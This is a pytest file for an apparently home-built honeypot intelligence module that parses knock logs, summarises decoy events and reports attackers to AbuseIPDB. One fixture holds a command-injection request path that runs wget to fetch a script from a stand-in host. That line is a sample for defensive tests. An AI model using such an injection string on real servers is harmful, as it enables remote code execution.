"""攻擊情報：敲門紀錄、誘餌紀錄、整理、AbuseIPDB 回報。"""
from __future__ import annotations

import json
import time

from plughub import intel as im

NOW = 1_800_000_000.0


def test_parse_knocks():
    txt = ("1.2.3.4,tcp:22 timeout 86000 packets 5 bytes 300\n10.0.2.5,udp:53 timeout 1 packets 1 bytes 1\n"
           "5.6.7.8,udp:1194 timeout 9 packets 0 bytes 0\nhash junk\n")
    assert im.parse_knocks(txt) == [("1.2.3.4", "tcp", 22, 5), ("5.6.7.8", "udp", 1194, 0)]


def test_read_new_follows_and_rotates(tmp_path):
    f = tmp_path / "e.jsonl"
    f.write_text('{"ip":"1.1.1.9","svc":"ssh"}\n{"ip":"-","svc":"decoy"}\n{"ip":"10.0.2.77"}\n{"ip":"2.2.2.2"', "utf-8")
    st: dict = {}
    assert [e["ip"] for e in im.read_new(f, st)] == ["1.1.1.9"]  # 沒寫完的最後一行下次再讀
    with open(f, "a") as fh:
        fh.write(',"svc":"http"}\n')
    assert [e["ip"] for e in im.read_new(f, st)] == ["2.2.2.2"]
    assert im.read_new(f, st) == []
    f.unlink()
    f.write_text('{"ip":"3.3.3.3"}\n', "utf-8")  # 換了新檔
    assert [e["ip"] for e in im.read_new(f, st)] == ["3.3.3.3"]


def _intel(tmp_path, events):
    (tmp_path / "decoy").mkdir()
    (tmp_path / "decoy" / "events.jsonl").write_text("".join(json.dumps(e) + "\n" for e in events), "utf-8")
    it = im.Intel(tmp_path)
    it.ingest_decoy()
    return it


EVENTS = [
    {"t": NOW - 100, "ip": "9.9.9.1", "svc": "ssh", "kind": "client", "user": "root", "ver": "SSH-2.0-Go"},
    {"t": NOW - 99, "ip": "9.9.9.1", "svc": "ssh", "kind": "login", "user": "root", "pass": "123456", "ver": "SSH-2.0-Go"},
    {"t": NOW - 98, "ip": "9.9.9.2", "svc": "telnet", "kind": "login", "user": "admin", "pass": "admin"},
    {"t": NOW - 97, "ip": "8.8.4.4", "svc": "http", "kind": "request", "method": "GET", "path": "/cgi-bin/;wget http://x/a.sh", "ua": "curl/8", "fp": "aa"},
    {"t": NOW - 96, "ip": "7.7.7.7", "svc": "http", "kind": "request", "method": "GET", "path": "/mcp", "ua": "python", "fp": "aa"},
    {"t": NOW - 95, "ip": "6.6.6.6", "svc": "http", "kind": "request", "method": "GET", "path": "/", "fp": "bb"},
]


def test_stats(tmp_path):
    it = _intel(tmp_path, EVENTS)
    it.add_knocks([("9.9.9.1", "tcp", 22, 4), ("5.5.5.5", "tcp", 23, 2), ("1.1.1.1", "tcp", 23, 9)], NOW)
    it.add_knocks([("5.5.5.5", "tcp", 23, 1)], NOW)  # 同一天：留最大的
    geo = lambda ip: {"country": "TW" if ip == "5.5.5.5" else "CN"}  # noqa: E731
    asn = lambda ip: {"asn": 4134, "org": "Chinanet"}  # noqa: E731
    s = it.stats(NOW - 86400, NOW + 1, geo, asn, lambda ip: ["blde"] if ip == "9.9.9.1" else [], skip={"1.1.1.1"})
    assert s["ips"] == 6 and s["knock_ips"] == 2
    assert s["ports"][0] == {"port": "tcp 22", "ips": 1, "pkts": 4} or s["ports"][0]["port"] == "tcp 23"
    assert dict(s["pairs"]) == {"root / 123456": 1, "admin / admin": 1}
    assert ("SSH-2.0-Go", 2) in s["tools"]
    assert s["clusters"] == [{"fp": "aa", "ips": 2}]
    assert s["exploit_ips"] == 1 and s["taiwan"] == ["5.5.5.5"]
    assert "/mcp" in s["new_paths"]
    assert s["top"][0]["ip"] == "9.9.9.1" and s["top"][0]["tags"] == ["blde"]
    assert s["countries"][0][0] == "CN" and s["orgs"][0][0] == "AS4134 Chinanet"


def test_abuse_report_once_per_week(tmp_path):
    it = _intel(tmp_path, EVENTS)
    posted = []
    n = it.abuse_report("k", NOW, post=lambda key, what, data: posted.append(data), can=lambda ip: ip != "9.9.9.2")
    assert n == 2  # 9.9.9.1 試 SSH、8.8.4.4 帶攻擊內容；9.9.9.2 不能報（家人）；/mcp、/ 只是看看
    by = {p["ip"]: p for p in posted}
    assert by["9.9.9.1"]["categories"] == "18,22" and "SSH login" in by["9.9.9.1"]["comment"]
    assert by["8.8.4.4"]["categories"] == "21,15"
    assert all("家" not in p["comment"] for p in posted)
    assert it.abuse_report("k", NOW + 3600, post=lambda *a: posted.append(a), can=lambda ip: ip != "9.9.9.2") == 0  # 7 天內不再報


def test_abuse_error_kept(tmp_path):
    it = _intel(tmp_path, EVENTS)

    def boom(*a):
        raise RuntimeError("429")
    assert it.abuse_report("k", NOW, post=boom) == 0
    assert "429" in it.s["error"] and it.s["reported"] == {}


def test_abuse_check_cache(tmp_path):
    it = _intel(tmp_path, [])
    calls = []

    def get(key, what, data):
        calls.append(data["ipAddress"])
        return {"data": {"abuseConfidenceScore": 100, "totalReports": 50, "usageType": "Data Center", "isp": "X"}}
    assert it.abuse_check("k", ["1.2.3.4"], NOW, get=get)["1.2.3.4"]["score"] == 100
    it.abuse_check("k", ["1.2.3.4"], NOW + 3600, get=get)
    assert calls == ["1.2.3.4"]


def test_prune(tmp_path):
    it = _intel(tmp_path, [{"t": NOW - 100 * 86400, "ip": "1.2.3.4", "svc": "ssh", "kind": "login"}])
    it.add_knocks([("1.2.3.4", "tcp", 22, 1)], NOW - 100 * 86400)
    it.prune(NOW)
    assert it.status()["decoy_rows"] == 0 and it.status()["knock_rows"] == 0


def test_abuse_text():
    assert im.abuse_cats("http", {"request"}, False) == [14, 21]
    assert im.abuse_comment("telnet", 3, False) == "Honeypot: Telnet login attempts (3 in 24h)"
    assert time.time() > 0


def test_novel_only_new_and_uncommon(tmp_path):
    it = _intel(tmp_path, EVENTS + [{"t": NOW - 90, "ip": "9.9.9.3", "svc": "ssh", "kind": "login", "user": "pi", "pass": "Taiwan2026!", "ver": "SSH-2.0-Go"}])
    items = it.novel(NOW - 1000)
    keys = {i["key"] for i in items}
    assert "p:/mcp" in keys and "v:SSH-2.0-Go" in keys
    assert "c:pi/Taiwan2026!" in keys and "c:root/123456" not in keys  # 常見密碼不問
    go = next(i for i in items if i["key"] == "v:SSH-2.0-Go")
    assert go["ips"] == 2 and go["n"] == 3
    it.mark_seen(keys)
    assert it.novel(NOW - 1000) == []


def test_knocks_skip_p2p_udp():
    txt = "1.2.3.4,udp:51912 timeout 1 packets 1 bytes 1\n5.6.7.8,tcp:51912 timeout 1 packets 2 bytes 1\n--\n51912\n"
    assert im.parse_knocks(txt) == [("5.6.7.8", "tcp", 51912, 2)]  # 只有 UDP 算點對點


def test_leftover_p2p_peers_are_not_knocks(tmp_path):
    """2026-12-26：7 天 12,784 個「敲門的」裡，4,333 個只是在找家裡裝置用過的點對點 UDP 埠（大多是中華電信的用戶）。"""
    it = _intel(tmp_path, [])
    peers = [(f"8.{i // 250}.{i % 250}.9", "udp", 58976, 1) for i in range(60)]
    it.add_knocks([*peers, ("9.9.9.1", "tcp", 22, 4), ("9.9.9.2", "udp", 53, 1), ("9.9.9.3", "udp", 40000, 1), ("9.9.9.4", "tcp", 58976, 1)], NOW)
    assert it.p2p_ports() == {58976}
    st = it.stats(NOW - 86400, NOW + 1, lambda ip: {"country": "TW"}, lambda ip: None, lambda ip: [])
    assert st["knock_ips"] == 4 and st["ips"] == 4 and all(p["port"] != "udp 58976" for p in st["ports"])  # 同一個埠的 TCP、人少的高位 UDP 埠照算
    pts, _hidden = it.map_points(NOW - 86400, NOW + 1, lambda ip: {"lat": 1.0, "lon": 2.0, "city": "X", "country": "TW"}, lambda ip: {"org": "O"})
    assert sum(p["n"] for p in pts) == 4


def test_map_points_layers(tmp_path):
    """一個 IP 只算在最深的一層；n 是幾個 IP，不是次數；家人不算。"""
    evs = EVENTS + [{"t": NOW - 90, "ip": "9.9.9.1", "svc": "ssh", "kind": "login", "user": "root", "pass": str(i)} for i in range(50)]
    evs += [{"t": NOW - 80, "ip": "6.6.6.6", "svc": "ssh", "kind": "shell", "user": "root", "pass": "x"}]
    it = _intel(tmp_path, evs)
    it.add_knocks([("9.9.9.1", "tcp", 22, 4), ("5.5.5.5", "tcp", 445, 2), ("5.5.5.6", "tcp", 445, 1), ("5.5.5.7", "tcp", 23, 1), ("4.4.4.4", "tcp", 1, 1)], NOW)
    geo = lambda ip: None if ip == "4.4.4.4" else {"lat": 10.0, "lon": 20.0, "city": "X", "country": "CN"}  # noqa: E731
    pts, hidden = it.map_points(NOW - 86400, NOW + 1, geo, lambda ip: {"org": "O"}, skip={"5.5.5.7"})
    by = {p["tags"][0]: p for p in pts}
    assert [p["tags"][0] for p in pts] == ["inside", "decoy", "knock"] and hidden == 0
    assert by["inside"]["ip_list"] == ["6.6.6.6"]
    assert by["decoy"]["n"] == 4 and by["decoy"]["tries"] == 54
    assert by["knock"]["n"] == 2 and by["knock"]["paths"] == ["tcp 445"]
    assert sum(by["knock"]["days"].values()) == 2
    json.dumps(pts)
    pts, hidden = it.map_points(NOW - 86400, NOW + 1, geo, lambda ip: None, limit=2)
    assert [p["tags"][0] for p in pts] == ["inside", "decoy"] and hidden == 1
